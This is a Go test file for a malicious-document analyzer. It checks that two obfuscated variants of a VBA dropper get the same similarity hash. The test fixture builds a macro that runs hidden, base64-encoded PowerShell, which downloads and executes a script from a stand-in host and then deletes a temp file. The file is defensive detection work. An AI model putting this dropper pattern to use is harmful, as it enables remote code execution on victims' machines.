package maldoctrace

import (
	"encoding/base64"
	"strings"
	"testing"

	"github.com/debugactiveprocess/MaldocTrace/report"
)

// Two builds of one dropper differ in names, string splitting and junk; the
// report gives them the same code similarity hash, on the module and on the
// script they both decode.
func TestCodeSimilarityInReport(t *testing.T) {
	build := func(v1, v2, junk, host string) string {
		script := "$a = 'http://" + host + "/x.ps1'; $b = New-Object Net.WebClient; IEX $b.DownloadString($a); Start-Sleep 3; Remove-Item $env:TEMP\\x.log"
		enc := base64.StdEncoding.EncodeToString(utf16le(script))
		return "Sub AutoOpen()\n" +
			"    Dim " + v1 + " As String, " + v2 + " As Object\n" +
			junk +
			"    " + v1 + " = \"powershell -nop -w hidden -enc \" & \"" + enc[:20] + "\" & \"" + enc[20:] + "\"\n" +
			"    Set " + v2 + " = CreateObject(\"WScript.Shell\")\n" +
			"    " + v2 + ".Run " + v1 + ", 0, False\n" +
			"End Sub\n"
	}
	a := AnalyzeVBA(build("cmd", "sh", "", "example.com"), "a.bas", Options{})
	b := AnalyzeVBA(build("qXz", "wPl", "    kJunk = 9912\n", "example.org"), "b.bas", Options{})
	if a.CodeSimilarity == nil || b.CodeSimilarity == nil {
		t.Fatalf("no code_similarity: %+v %+v", a.CodeSimilarity, b.CodeSimilarity)
	}
	if a.CodeSimilarity.Hash != b.CodeSimilarity.Hash || a.CodeSimilarity.SimHash != b.CodeSimilarity.SimHash {
		t.Errorf("variants hash differently: %+v %+v", a.CodeSimilarity, b.CodeSimilarity)
	}
	if got := a.CodeSimilarity.Languages; len(got) != 1 || got[0] != "vba" {
		t.Errorf("languages = %v", got)
	}
	if a.CodeSimilarity.Blocks != 1 {
		t.Errorf("blocks = %d", a.CodeSimilarity.Blocks)
	}
	ps := func(r *report.Report) *report.CodeSimilarity {
		for _, p := range r.DecodedPayloads {
			if p.Language == "PowerShell" && p.Similarity != nil {
				return p.Similarity
			}
		}
		return nil
	}
	pa, pb := ps(a), ps(b)
	if pa == nil || pb == nil {
		t.Fatalf("PowerShell payload not hashed: %+v %+v", a.DecodedPayloads, b.DecodedPayloads)
	}
	if pa.Hash != pb.Hash {
		t.Errorf("recovered scripts hash differently: %+v %+v", pa, pb)
	}
	if !strings.Contains(report.RenderText(a), "Code similarity: "+a.CodeSimilarity.Hash) {
		t.Error("text output has no code similarity line")
	}
	// A script too short to hash has no entry.
	if r := AnalyzeVBA("Sub A()\nEnd Sub\n", "c.bas", Options{}); r.CodeSimilarity != nil {
		t.Errorf("hashed an empty procedure: %+v", r.CodeSimilarity)
	}
}

func utf16le(s string) []byte {
	var b []byte
	for _, r := range s {
		b = append(b, byte(r), byte(r>>8))
	}
	return b
}
